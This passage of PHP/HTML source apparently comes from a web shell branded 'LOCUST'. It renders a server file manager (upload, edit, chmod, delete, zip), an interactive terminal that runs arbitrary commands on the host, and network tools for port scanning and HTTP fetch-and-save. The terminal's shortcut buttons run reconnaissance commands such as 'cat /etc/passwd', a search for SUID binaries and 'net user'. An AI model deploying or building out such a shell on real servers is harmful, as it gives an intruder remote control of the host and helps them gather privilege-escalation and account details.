        <span style="color:#ef4444; font-weight:700;"><i data-lucide="shield-off" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#ef4444;margin-right:2px;"></i>disabled:</span>
        <span style="color:#e2e8f0;"><?php echo hh($disabled); ?></span>
      </div>
      <?php if ($ramInfo !== '') { ?>
      <div>
        <span style="color:#06d6a0; font-weight:700;"><i data-lucide="activity" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#06d6a0;margin-right:2px;"></i>ram:</span>
        <span style="color:#e2e8f0;"><?php echo hh($ramInfo); ?></span>
      </div>
      <?php } ?>
      <?php if ($diskInfo !== 'N/A') { ?>
      <div>
        <span style="color:#f59e0b; font-weight:700;"><i data-lucide="hard-drive" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#f59e0b;margin-right:2px;"></i>disk:</span>
        <span style="color:#e2e8f0;"><?php echo hh($diskInfo); ?></span>
      </div>
      <?php } ?>
    </div>

    <!-- Line 4: CWD & Shell Version -->
    <div style="display:flex; align-items:center; gap:20px; flex-wrap:wrap; border-top:1px solid rgba(255,255,255,0.06); padding-top:6px; margin-top:2px;">
      <div style="display:flex; align-items:center; gap:6px; flex-wrap:wrap;">
        <span style="color:#00f5d4; font-weight:700;"><i data-lucide="folder-tree" class="icon" style="width:14px;height:14px;vertical-align:middle;color:#00f5d4;margin-right:2px;"></i>cwd:</span>
        <span style="color:#fde047; font-weight:600;"><?php echo hh($cwd); ?></span>
      </div>
      <div>
        <span style="color:#ff2a5f; font-weight:700;">shell:</span>
        <span style="color:#e2e8f0;"><?php echo hh($VERSION); ?> - PHP 7.3+</span>
      </div>
    </div>
  </div>

  <div style="margin-top:10px;">
    <?php echo render_breadcrumbs($cwd); ?>
  </div>
</div>

<?php if ($msg !== '') { ?>
  <div class="msg-banner" role="status"<?php echo $msgIsError ? ' style="color:var(--red);border-color:var(--red);"' : ''; ?>><i data-lucide="<?php echo $msgIsError ? 'circle-alert' : 'check-circle'; ?>" class="icon"></i> <?php echo hh($msg); ?></div>
<?php } ?>

<?php if (panel_state_degraded()) { ?>
  <div class="msg-banner" role="alert" style="color:var(--yellow);border-color:var(--yellow);"><i data-lucide="circle-alert" class="icon"></i> Lockout and rate-limit protection is inactive: the panel cannot write its state file (no writable temp, upload or session directory). Brute-force bans and the API rate limit do not apply on this host.</div>
<?php } ?>

<!-- Quick Toolbar -->
<div class="card" id="uploadZone" style="padding:10px 14px;">
  <div style="display:flex; flex-wrap:wrap; align-items:center; justify-content:space-between; gap:10px;">
    <!-- Left: Upload & Quick Create -->
    <div style="display:flex; flex-wrap:wrap; align-items:center; gap:8px;">
      <form id="uploadForm" method="post" enctype="multipart/form-data" style="display:inline-flex; align-items:center; gap:6px; margin:0;"><?php echo csrf_field(); ?>
        <label class="file-upload-label" id="uploadLabel" title="Choose files or drop them onto this toolbar">
          <i data-lucide="upload" class="icon"></i>
          <span id="uploadTxt">Choose File</span>
          <input type="file" name="upload[]" multiple onchange="document.getElementById('uploadTxt').innerText = this.files.length > 1 ? this.files.length + ' files selected' : (this.files[0] ? this.files[0].name : 'Choose File');">
        </label>
        <button type="submit" id="uploadButton" class="btn btn-primary btn-sm"><i data-lucide="upload-cloud" class="icon"></i> Upload</button>
      </form>
      
      <div style="height:20px; width:1px; background:var(--border);"></div>

      <form method="post" style="display:inline-flex; align-items:center; gap:4px; margin:0;"><?php echo csrf_field(); ?>
        <input name="newfile" required placeholder="filename.txt" style="width:130px; padding:5px 8px;">
        <button class="btn btn-sm"><i data-lucide="file-plus" class="icon"></i> +File</button>
      </form>

      <form method="post" style="display:inline-flex; align-items:center; gap:4px; margin:0;"><?php echo csrf_field(); ?>
        <input name="newdir" required placeholder="directory name" style="width:120px; padding:5px 8px;">
        <button class="btn btn-sm"><i data-lucide="folder-plus" class="icon"></i> +Dir</button>
      </form>

      <form method="post" style="display:inline-flex; align-items:center; gap:4px; margin:0;"><?php echo csrf_field(); ?>
        <input name="touch" required placeholder="touch file" style="width:105px; padding:5px 8px;">
        <button class="btn btn-sm"><i data-lucide="clock" class="icon"></i> Touch</button>
      </form>
    </div>

    <!-- Right: Quick Jump Path -->
    <form method="get" style="display:inline-flex; align-items:center; gap:4px; margin:0; flex-grow:1; max-width:380px; justify-content:flex-end;">
      <input name="d" required value="<?php echo hh($cwd); ?>" placeholder="Enter path..." style="width:100%; min-width:160px; padding:5px 8px;">
      <button class="btn btn-cyan btn-sm"><i data-lucide="arrow-right" class="icon"></i> Go</button>
    </form>
  </div>
</div>

<div id="uploadFeedback" style="margin:-4px 0 12px;font-size:11px;color:var(--text-muted);">
  <span>Drop files onto the toolbar, then Upload. Per file: <?php echo hh(ini_get('upload_max_filesize')); ?> · Total request: <?php echo hh(ini_get('post_max_size')); ?> · <?php echo (int)ini_get('max_file_uploads'); ?> files maximum.</span>
  <progress id="uploadProgress" max="100" value="0" hidden style="width:160px;accent-color:var(--red);vertical-align:middle;"></progress>
  <span id="uploadStatus" role="status" aria-live="polite"></span>
</div>

<!-- Advanced Operations Card -->
<div class="card" style="margin-bottom:12px;">
  <details<?php echo isset($searchResults) || isset($contentResults) ? ' open' : ''; ?>>
    <summary style="cursor:pointer; color:var(--cyan); font-family:'JetBrains Mono',monospace; font-weight:700; font-size:12px; display:flex; align-items:center; gap:6px;">
      <i data-lucide="sliders" class="icon"></i> Advanced File Utilities (Batch, Search &amp; Archive)
    </summary>
    <div style="display:grid; grid-template-columns:repeat(auto-fit, minmax(260px, 1fr)); gap:12px; margin-top:14px;">
      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--yellow); font-size:12px; margin-bottom:6px;"><i data-lucide="copy" class="icon"></i> Copy File/Dir</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="cp_from" required placeholder="source path" style="width:100%; margin-bottom:4px;">
          <input name="cp_to" required placeholder="destination path" style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm btn-amber" style="width:100%;">Copy</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--yellow); font-size:12px; margin-bottom:6px;"><i data-lucide="move" class="icon"></i> Move/Rename File/Dir</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="mv_from" required placeholder="source path" style="width:100%; margin-bottom:4px;">
          <input name="mv_to" required placeholder="destination path" style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm btn-amber" style="width:100%;">Move</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--cyan); font-size:12px; margin-bottom:6px;"><i data-lucide="folder-plus" class="icon"></i> Create Directories (Batch)</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="mkdirs" required placeholder="dir1, dir2/sub, dir3..." style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm btn-cyan" style="width:100%;">Create All</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--cyan); font-size:12px; margin-bottom:6px;"><i data-lucide="search" class="icon"></i> Search Files by Name</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="search_name" value="<?php echo hh(get_val($_POST, 'search_name', '')); ?>" placeholder="name or wildcard (e.g. *.php)" required style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm btn-cyan" style="width:100%;">Search Names</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--green); font-size:12px; margin-bottom:6px;"><i data-lucide="file-search" class="icon"></i> Search File Contents (Grep)</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="search_content" value="<?php echo hh(get_val($_POST, 'search_content', '')); ?>" placeholder="text to find (files under 1 MB)" required style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm" style="width:100%; color:var(--green); border-color:var(--green);">Search Content</button>
        </form>
      </div>

      <?php $zipAvailable = class_exists('ZipArchive'); ?>
      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--purple); font-size:12px; margin-bottom:6px;"><i data-lucide="archive" class="icon"></i> Zip / Unzip Archives</div>
        <?php if (!$zipAvailable) { ?><div style="color:var(--text-muted);font-size:11px;margin-bottom:6px;">Unavailable: enable the PHP ZIP extension.</div><?php } ?>
        <form method="post" style="margin-bottom:6px;"><?php echo csrf_field(); ?>
          <input name="zip_path" required placeholder="path to folder to zip" style="width:100%; margin-bottom:4px;">
          <button class="btn btn-sm" <?php echo $zipAvailable ? '' : 'disabled'; ?> style="width:100%; color:var(--purple); border-color:var(--purple);">Create Zip</button>
        </form>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="unzip_path" required placeholder="path to file.zip to extract" style="width:100%; margin-bottom:4px;">
          <button class="btn btn-sm" <?php echo $zipAvailable ? '' : 'disabled'; ?> style="width:100%; color:var(--purple); border-color:var(--purple);">Extract Zip</button>
        </form>
      </div>
    </div>

    <?php
    if (isset($searchResults)) {
        echo '<div style="margin-top:14px; padding:10px; background:var(--bg); border:1px solid var(--cyan); border-radius:6px;">';
        echo '<b style="color:var(--cyan); font-family:\'JetBrains Mono\',monospace; font-size:12px;"><i data-lucide="check-circle" class="icon"></i> File Name Search Results (' . count($searchResults) . '):</b>';
        echo '<div style="margin-top:8px; max-height:200px; overflow:auto;">';
        if (!$searchResults) { echo '<div style="color:var(--text-muted);">No matches found.</div>'; }
        if (count($searchResults) === 200) { echo '<div style="color:var(--text-muted);">Showing the first 200 matches.</div>'; }
        foreach ($searchResults as $r) {
            $link = is_dir($r) ? '?d=' . hh(rawurlencode($r)) : '?d=' . hh(rawurlencode($cwd)) . '&amp;view=' . hh(rawurlencode($r));
            echo '<div style="padding:2px 0;"><a href="' . $link . '" style="color:var(--cyan); font-family:\'JetBrains Mono\',monospace; font-size:11px;">' . hh($r) . '</a></div>';
        }
        echo '</div></div>';
    }
    if (isset($contentResults)) {
        echo '<div style="margin-top:14px; padding:10px; background:var(--bg); border:1px solid var(--green); border-radius:6px;">';
        echo '<b style="color:var(--green); font-family:\'JetBrains Mono\',monospace; font-size:12px;"><i data-lucide="check-circle" class="icon"></i> Content Search Results (' . count($contentResults) . '):</b>';
        echo '<div style="margin-top:8px; max-height:200px; overflow:auto;">';
        if (!$contentResults) { echo '<div style="color:var(--text-muted);">No matches found.</div>'; }
        if (count($contentResults) === 100) { echo '<div style="color:var(--text-muted);">Showing the first 100 matches.</div>'; }
        foreach ($contentResults as $r) {
            echo '<div style="padding:2px 0;"><a href="?d=' . hh(rawurlencode($cwd)) . '&amp;view=' . hh(rawurlencode($r)) . '" style="color:var(--green); font-family:\'JetBrains Mono\',monospace; font-size:11px;">' . hh($r) . '</a></div>';
        }
        echo '</div></div>';
    }
    ?>
  </details>
</div>

<?php $trashItems = trash_items(); ?>
<div class="card" style="margin-bottom:12px;">
  <details<?php echo isset($_POST['restore_item']) || isset($_POST['purge_item']) || isset($_POST['delete_path']) || isset($_POST['bulk_delete']) ? ' open' : ''; ?>>
    <summary style="cursor:pointer;color:var(--yellow);font-family:'JetBrains Mono',monospace;font-weight:700;font-size:12px;"><i data-lucide="archive-restore" class="icon"></i> Recycle Bin (<?php echo count($trashItems); ?>)</summary>
    <p style="font-size:11px;color:var(--text-muted);margin:10px 0;">Limit: 100 MB / 200 items. No automatic expiry; remove items individually to free space. Stored outside the web root in host temporary storage; host cleanup can remove it. Restore never overwrites an existing path.</p>
    <?php if (!$trashItems) { ?><div style="color:var(--text-muted);font-size:12px;">Recycle Bin is empty.</div><?php } ?>
    <?php foreach ($trashItems as $trashItem) { ?>
      <div style="display:flex;flex-wrap:wrap;align-items:center;gap:8px;padding:8px 0;border-top:1px solid var(--border);">
        <span style="flex:1;min-width:180px;overflow-wrap:anywhere;color:var(--text);font-size:12px;"><?php echo hh($trashItem['original']); ?></span>
        <span class="badge-size"><?php echo format_size($trashItem['bytes']); ?> · <?php echo date('Y-m-d H:i', $trashItem['deleted_at']); ?></span>
        <form method="post" style="margin:0;"><?php echo csrf_field(); ?><button class="btn btn-cyan btn-sm" name="restore_item" value="<?php echo hh($trashItem['id']); ?>"><i data-lucide="undo-2" class="icon"></i> Restore</button></form>
        <form method="post" style="margin:0;" onsubmit="return confirm('Permanently remove this Recycle Bin item? This cannot be undone.');"><?php echo csrf_field(); ?><button class="btn btn-sm" name="purge_item" value="<?php echo hh($trashItem['id']); ?>"><i data-lucide="trash-2" class="icon"></i> Remove permanently</button></form>
      </div>
    <?php } ?>
  </details>
</div>
<div style="display:flex;align-items:center;flex-wrap:wrap;gap:8px;margin-bottom:8px;">
  <input type="search" id="fileFilter" aria-label="Filter filenames on this page" placeholder="Filter this page..." style="width:220px;padding:5px 8px;">
  <span id="filterCount" class="badge-size" role="status">Filtering applies to this page only.</span>
</div>

<!-- Files Table -->
<div class="table-wrap">
  <table>
    <thead>
      <tr>
        <th style="width:36%;"><div style="display:flex;align-items:center;gap:8px;"><input type="checkbox" id="selectAll" aria-label="Select all items on this page" style="accent-color:var(--red);" onchange="toggleSelection(this.checked);"><?php echo table_heading('Name', 'name'); ?></div></th>
        <th style="width:10%;"><?php echo table_heading('Size', 'size'); ?></th>
        <th style="width:10%;"><?php echo table_heading('Perms', 'perm'); ?></th>
        <th style="width:15%;"><?php echo table_heading('Modified', 'mtime'); ?></th>
        <th style="width:29%;">Actions</th>
      </tr>
    </thead>
    <tbody>
    <?php
    $i = 0; $n = count($all);
    while ($i < $n) {
        $it = $all[$i];
        $full = $cwd . '/' . $it;
        
        // Parent directory
        if ($it === '..') {
            echo '<tr>';
            echo '<td><a href="?d=' . hh(rawurlencode($parent)) . '" class="cell-name" style="color:var(--cyan);"><i data-lucide="corner-left-up" class="icon icon-parent"></i> <span style="font-weight:bold;">..</span> <span style="color:var(--text-muted); font-size:11px;">(parent directory)</span></a></td>';
            echo '<td><span class="badge-size">-</span></td>';
            echo '<td><span class="badge-size">-</span></td>';
            echo '<td><span class="badge-size">-</span></td>';
            echo '<td><a href="?d=' . hh(rawurlencode($parent)) . '" class="act-btn act-view" style="color:var(--cyan); border-color:rgba(0,245,212,0.3);"><i data-lucide="corner-left-up" class="icon" style="width:12px;height:12px;"></i> open parent</a></td>';
            echo '</tr>';
            $i++;
            continue;
        }
        
        $isDir = @is_dir($full);
        $isHidden = (substr($it, 0, 1) === '.');
        $size = $isDir ? '-' : format_size(@filesize($full));
        $perm = substr(sprintf('%o', @fileperms($full)), -4);
        $mtime = @filemtime($full);
        $mod = $mtime ? date('Y-m-d H:i', $mtime) : '?';
        $iconInfo = get_file_icon_info($it, $isDir);
        
        echo '<tr class="file-row" data-filename="' . hh($it) . '">';
        echo '<td>';
        echo '<div class="cell-name">';
        echo '<input type="checkbox" class="file-select" name="selected[]" form="bulkForm" value="' . hh($full) . '" aria-label="Select ' . hh($it) . '" style="accent-color:var(--red);" onchange="updateSelection();">';
        if ($isDir) { echo '<a href="?d=' . hh(rawurlencode($full)) . '" style="color:var(--yellow);font-weight:600;display:flex;align-items:center;gap:8px;flex:1;">'; }
        echo '<i data-lucide="' . $iconInfo['icon'] . '" class="' . $iconInfo['class'] . '"></i> ';
        if ($isDir) {
            echo '<span>' . hh($it) . '</span></a>';
        } else {
            echo '<span style="color:var(--text);">' . hh($it) . '</span>';
        }
        if ($isHidden) {
            echo ' <span class="file-badge" style="background:rgba(255,183,3,0.1); color:var(--yellow); border:1px solid rgba(255,183,3,0.3);">HIDDEN</span>';
        }
        echo '</div>';
        echo '</td>';
        
        echo '<td><span class="badge-size">' . $size . '</span></td>';
        echo '<td><span class="file-badge badge-perm">' . $perm . '</span></td>';
        echo '<td><span class="badge-time">' . $mod . '</span></td>';
        
        echo '<td>';
        echo '<div style="display:flex; flex-wrap:wrap; gap:3px;">';
        $actionData = ' data-path="' . hh($full) . '" data-name="' . hh($it) . '" data-mode="' . hh(substr($perm, -3)) . '"';
        if (!$isDir) {
            echo '<a href="?d=' . hh(rawurlencode($cwd)) . '&amp;view=' . hh(rawurlencode($full)) . '" class="act-btn act-view" title="View File"><i data-lucide="eye" class="icon" style="width:11px;height:11px;"></i> view</a>';
            echo '<a href="?d=' . hh(rawurlencode($cwd)) . '&amp;edit=' . hh(rawurlencode($full)) . '" class="act-btn act-edit" title="Edit File"><i data-lucide="edit-3" class="icon" style="width:11px;height:11px;"></i> edit</a>';
            echo '<a href="?dl=' . hh(rawurlencode($full)) . '" class="act-btn act-dl" title="Download"><i data-lucide="download" class="icon" style="width:11px;height:11px;"></i> download</a>';
        }
        echo '<a href="#"' . $actionData . ' onclick="return fileAction(this, \'rename\');" class="act-btn act-rn" title="Rename"><i data-lucide="tag" class="icon" style="width:11px;height:11px;"></i> rename</a>';
        echo '<a href="#"' . $actionData . ' onclick="return fileAction(this, \'chmod\');" class="act-btn act-chmod" title="Permissions"><i data-lucide="shield" class="icon" style="width:11px;height:11px;"></i> chmod</a>';
        echo '<a href="#"' . $actionData . ' onclick="return fileAction(this, \'copy\');" class="act-btn act-copy" title="Copy"><i data-lucide="copy" class="icon" style="width:11px;height:11px;"></i> copy</a>';
        echo '<a href="#"' . $actionData . ' onclick="return fileAction(this, \'move\');" class="act-btn act-move" title="Move"><i data-lucide="move" class="icon" style="width:11px;height:11px;"></i> move</a>';
        if ($isDir && class_exists('ZipArchive')) {
            echo '<a href="#"' . $actionData . ' onclick="return fileAction(this, \'zip\');" class="act-btn act-zip" title="Zip"><i data-lucide="archive" class="icon" style="width:11px;height:11px;"></i> zip</a>';
        }
        echo '<a href="#"' . $actionData . ' onclick="return fileAction(this, \'delete\');" class="act-btn act-del" title="Delete"><i data-lucide="trash-2" class="icon" style="width:11px;height:11px;"></i> delete</a>';
        echo '</div>';
        echo '</td>';
        echo '</tr>';
        $i++;
    }
    ?>
    <?php if ($totalEntries === 0) { ?><tr><td colspan="5" style="color:var(--text-muted);"><?php echo $dh ? 'This directory is empty.' : 'Cannot read this directory. Check permissions.'; ?></td></tr><?php } ?>
    <tr id="filterEmpty" hidden><td colspan="5" style="color:var(--text-muted);">No filenames match on this page.</td></tr>
    </tbody>
  </table>
  <div style="display:flex;align-items:center;justify-content:space-between;flex-wrap:wrap;gap:8px;padding:10px 14px;">
    <form id="bulkForm" method="post" style="display:flex;align-items:center;gap:8px;margin:0;" onsubmit="return confirmBulkAction(event);">
      <?php echo csrf_field(); ?>
      <span id="selectionCount" class="badge-size">0 selected</span>
      <button type="submit" name="bulk_delete" value="1" id="bulkDelete" class="btn btn-sm" disabled title="Move selected items to Recycle Bin"><i data-lucide="trash-2" class="icon"></i> Delete selected</button>
      <button type="submit" name="download_selected" value="1" id="bulkZip" class="btn btn-sm" disabled data-available="<?php echo class_exists('ZipArchive') ? '1' : '0'; ?>" title="<?php echo class_exists('ZipArchive') ? 'Download selected files and folders as ZIP (100 MB / 5000 entries)' : 'Unavailable: enable the PHP ZIP extension'; ?>"><i data-lucide="download" class="icon"></i> Download ZIP</button>
    </form>
    <div style="display:flex;align-items:center;flex-wrap:wrap;gap:8px;">
      <span class="badge-size"><?php echo $totalEntries; ?> items · Page <?php echo $page; ?> / <?php echo $totalPages; ?></span>
      <?php if ($page > 1) { ?><a class="act-btn" href="<?php echo page_url(array('page' => $page - 1)); ?>">Previous</a><?php } ?>
      <?php if ($page < $totalPages) { ?><a class="act-btn" href="<?php echo page_url(array('page' => $page + 1)); ?>">Next</a><?php } ?>
      <form method="get" style="display:inline-flex;align-items:center;gap:4px;margin:0;">
        <input type="hidden" name="d" value="<?php echo hh($cwd); ?>"><input type="hidden" name="sort" value="<?php echo hh($sort); ?>"><input type="hidden" name="order" value="<?php echo hh($order); ?>">
        <select name="per_page" aria-label="Items per page" class="btn btn-sm" style="background:var(--bg);color:var(--text);" onchange="this.form.submit();"><?php foreach (array(25, 50, 100) as $count) { echo '<option value="' . $count . '"' . ($perPage === $count ? ' selected' : '') . '>' . $count . ' / page</option>'; } ?></select>
      </form>
    </div>
  </div>
</div>

<!-- Hidden Helper Forms -->
<form id="rn" method="post" style="display:none;"><?php echo csrf_field(); ?><input name="rn_from"><input name="rn_to"></form>
<form id="cm" method="post" style="display:none;"><?php echo csrf_field(); ?><input name="chmod_path"><input name="chmod_val"></form>
<form id="cpf" method="post" style="display:none;"><?php echo csrf_field(); ?><input name="cp_from"><input name="cp_to"></form>
<form id="mvf" method="post" style="display:none;"><?php echo csrf_field(); ?><input name="mv_from"><input name="mv_to"></form>
<form id="zpf" method="post" style="display:none;"><?php echo csrf_field(); ?><input name="zip_path"></form>
<form id="deleteForm" method="post" style="display:none;"><?php echo csrf_field(); ?><input name="delete_path"></form>

<!-- REAL INTERACTIVE TERMINAL CONSOLE -->
<div class="term-card" id="terminal-section">
  <div class="term-topbar">
    <div class="term-dots">
      <button type="button" class="term-dot dot-red" title="Close" aria-label="Close terminal" onclick="closeTerminal();"></button>
      <button type="button" class="term-dot dot-yellow" title="Minimize" aria-label="Minimize terminal" onclick="minimizeTerminal();"></button>
      <button type="button" class="term-dot dot-green" title="Maximize" aria-label="Maximize terminal" onclick="maximizeTerminal();"></button>
      <span class="term-title-text" style="margin-left:8px;">
        <?php echo $isWinOS ? 'cmd.exe (Windows NT)' : 'bash - ' . hh($user) . '@' . hh($host); ?>
      </span>
    </div>
    <div style="display:flex; gap:6px;">
      <button type="button" id="stopCommand" onclick="stopWaiting();" class="btn btn-sm" style="display:none;font-size:10px;padding:2px 8px;" title="Stops waiting; the command may continue until the server's 30-second limit."><i data-lucide="square" class="icon" style="width:11px;height:11px;"></i> Stop waiting</button>
      <button type="button" onclick="clearTerm();" class="btn btn-sm" style="font-size:10px; padding:2px 8px;"><i data-lucide="eraser" class="icon" style="width:11px;height:11px;"></i> Clear</button>
      <button type="button" onclick="copyTerm();" id="copyBtn" class="btn btn-sm" style="font-size:10px; padding:2px 8px;"><i data-lucide="copy" class="icon" style="width:11px;height:11px;"></i> Copy</button>
    </div>
  </div>

  <div class="term-body" id="termBody" onclick="focusTermInput();">
    <div style="color:#64748b; margin-bottom:12px; font-size:11px;">
      [LOCUST Interactive Terminal] &bull; Connected to <?php echo hh($srv); ?> &bull; Type commands &amp; press Enter. Use Up/Down arrows for history.
    </div>
    
    <div id="termHistory">
      <?php if ($cmdOut !== '') { ?>
        <div class="term-history-entry">
          <div class="term-line-cmd">
            <span class="term-prompt-user"><?php echo hh($user); ?>@<?php echo hh($host); ?></span>:<span class="term-prompt-path"><?php echo hh($cwd); ?></span><span class="term-prompt-sym"><?php echo $isWinOS ? '&gt;' : '$'; ?></span>
            <span><?php echo hh(get_val($_POST, 'cmd', '')); ?></span>
          </div>
          <div class="term-output-block"><?php echo hh($cmdOut); ?></div>
        </div>
      <?php } ?>
    </div>

    <!-- Active Input Line -->
    <div class="term-active-line" id="termActiveLine">
      <span class="term-prompt-user" id="promptUser"><?php echo hh($user); ?>@<?php echo hh($host); ?></span>:<span class="term-prompt-path" id="promptPath"><?php echo hh($cwd); ?></span><span class="term-prompt-sym" id="promptSym"><?php echo $isWinOS ? '&gt;' : '$'; ?></span>
      <input type="text" id="termInput" class="term-input" autocomplete="off" autocorrect="off" autocapitalize="off" spellcheck="false" placeholder="type command...">
    </div>
  </div>

  <!-- Quick Shortcut Tags -->
  <div class="quick-tags">
    <span class="info-label" style="font-size:11px; align-self:center;">Shortcuts:</span>
    <?php if (!$isWinOS) { ?>
      <span class="q-tag" onclick="execQuick('ls -la')">ls -la</span>
      <span class="q-tag" onclick="execQuick('id')">id</span>
      <span class="q-tag" onclick="execQuick('whoami')">whoami</span>
      <span class="q-tag" onclick="execQuick('uname -a')">uname -a</span>
      <span class="q-tag" onclick="execQuick('pwd')">pwd</span>
      <span class="q-tag" onclick="execQuick('cat /etc/passwd')">cat /etc/passwd</span>
      <span class="q-tag" onclick="execQuick('ps aux')">ps aux</span>
      <span class="q-tag" onclick="execQuick('netstat -tulnp')">netstat -tulnp</span>
      <span class="q-tag" onclick="execQuick('ifconfig')">ifconfig</span>
      <span class="q-tag" onclick="execQuick('find / -perm -4000 -type f 2>/dev/null')">SUID files</span>
    <?php } else { ?>
      <span class="q-tag" onclick="execQuick('dir')">dir</span>
      <span class="q-tag" onclick="execQuick('whoami /all')">whoami /all</span>
      <span class="q-tag" onclick="execQuick('ipconfig /all')">ipconfig /all</span>
      <span class="q-tag" onclick="execQuick('netstat -ano')">netstat -ano</span>
      <span class="q-tag" onclick="execQuick('tasklist')">tasklist</span>
      <span class="q-tag" onclick="execQuick('net user')">net user</span>
      <span class="q-tag" onclick="execQuick('systeminfo')">systeminfo</span>
      <span class="q-tag" onclick="execQuick('php -v')">php -v</span>
    <?php } ?>
  </div>
</div>

<!-- Network & Utility Tools Card -->
<div class="card" style="margin-bottom:12px;">
  <details<?php echo $toolResults ? ' open' : ''; ?>>
    <summary style="cursor:pointer; color:var(--green); font-family:'JetBrains Mono',monospace; font-weight:700; font-size:12px; display:flex; align-items:center; gap:6px;">
      <i data-lucide="globe" class="icon"></i> Network &amp; Utility Tools (HTTP, DNS, Ports, WHOIS, Hash, Encode)
    </summary>
    <div style="display:grid; grid-template-columns:repeat(auto-fit, minmax(260px, 1fr)); gap:12px; margin-top:14px;">
      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--green); font-size:12px; margin-bottom:6px;"><i data-lucide="globe" class="icon"></i> HTTP Request (curl / wget)</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="tool_http_url" value="<?php echo hh(get_val($_POST, 'tool_http_url', '')); ?>" required placeholder="https://example.com/file.zip" style="width:100%; margin-bottom:4px;">
          <select name="tool_http_method" style="width:100%; margin-bottom:4px;">
            <?php foreach (array('GET', 'POST', 'PUT', 'DELETE', 'HEAD') as $httpMethod) { ?><option value="<?php echo $httpMethod; ?>"<?php echo get_val($_POST, 'tool_http_method', 'GET') === $httpMethod ? ' selected' : ''; ?>><?php echo $httpMethod; ?></option><?php } ?>
          </select>
          <textarea name="tool_http_headers" rows="3" placeholder="headers, one per line: Name: value" style="width:100%; height:54px; margin-bottom:4px;"><?php echo hh(get_val($_POST, 'tool_http_headers', '')); ?></textarea>
          <textarea name="tool_http_body" rows="3" placeholder="request body (POST, PUT, DELETE)" style="width:100%; height:54px; margin-bottom:4px;"><?php echo hh(get_val($_POST, 'tool_http_body', '')); ?></textarea>
          <input name="tool_http_save" value="<?php echo hh(get_val($_POST, 'tool_http_save', '')); ?>" placeholder="save download to path (optional)" style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm" style="width:100%; color:var(--green); border-color:var(--green);">Send Request</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--cyan); font-size:12px; margin-bottom:6px;"><i data-lucide="network" class="icon"></i> DNS Lookup</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="tool_dns_host" value="<?php echo hh(get_val($_POST, 'tool_dns_host', '')); ?>" required placeholder="example.com or 1.1.1.1" style="width:100%; margin-bottom:4px;">
          <select name="tool_dns_type" style="width:100%; margin-bottom:6px;">
            <?php foreach (array('ALL', 'A', 'AAAA', 'MX', 'NS', 'TXT', 'CNAME', 'SOA') as $dnsType) { ?><option value="<?php echo $dnsType; ?>"<?php echo get_val($_POST, 'tool_dns_type', 'ALL') === $dnsType ? ' selected' : ''; ?>><?php echo $dnsType; ?></option><?php } ?>
          </select>
          <button class="btn btn-sm btn-cyan" style="width:100%;">Resolve</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--yellow); font-size:12px; margin-bottom:6px;"><i data-lucide="plug" class="icon"></i> Port Check</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="tool_port_host" value="<?php echo hh(get_val($_POST, 'tool_port_host', '')); ?>" required placeholder="host or IP" style="width:100%; margin-bottom:4px;">
          <input name="tool_port_list" value="<?php echo hh(get_val($_POST, 'tool_port_list', '')); ?>" required placeholder="ports, e.g. 22, 80, 443 (max 20)" style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm btn-amber" style="width:100%;">Scan Ports</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--purple); font-size:12px; margin-bottom:6px;"><i data-lucide="info" class="icon"></i> WHOIS</div>
        <form method="post"><?php echo csrf_field(); ?>
          <input name="tool_whois_query" value="<?php echo hh(get_val($_POST, 'tool_whois_query', '')); ?>" required placeholder="domain or IP" style="width:100%; margin-bottom:4px;">
          <input name="tool_whois_server" value="<?php echo hh(get_val($_POST, 'tool_whois_server', '')); ?>" placeholder="server (default whois.iana.org)" style="width:100%; margin-bottom:6px;">
          <button class="btn btn-sm" style="width:100%; color:var(--purple); border-color:var(--purple);">Look Up</button>
        </form>
      </div>

      <div style="background:var(--bg); padding:10px 12px; border:1px solid var(--border); border-radius:6px;">
        <div style="font-weight:600; color:var(--red); font-size:12px; margin-bottom:6px;"><i data-lucide="hash" class="icon"></i> Hash</div>
        <form method="post"><?php echo csrf_field(); ?>
          <select name="tool_hash_algorithm" style="width:100%; margin-bottom:4px;">
            <?php foreach (array('sha256', 'md5', 'sha1', 'sha512', 'crc32b') as $hashAlgorithm) { ?><option value="<?php echo $hashAlgorithm; ?>"<?php echo get_val($_POST, 'tool_hash_algorithm', 'sha256') === $hashAlgorithm ? ' selected' : ''; ?>><?php echo $hashAlgorithm; ?></option><?php } ?>
          </select>
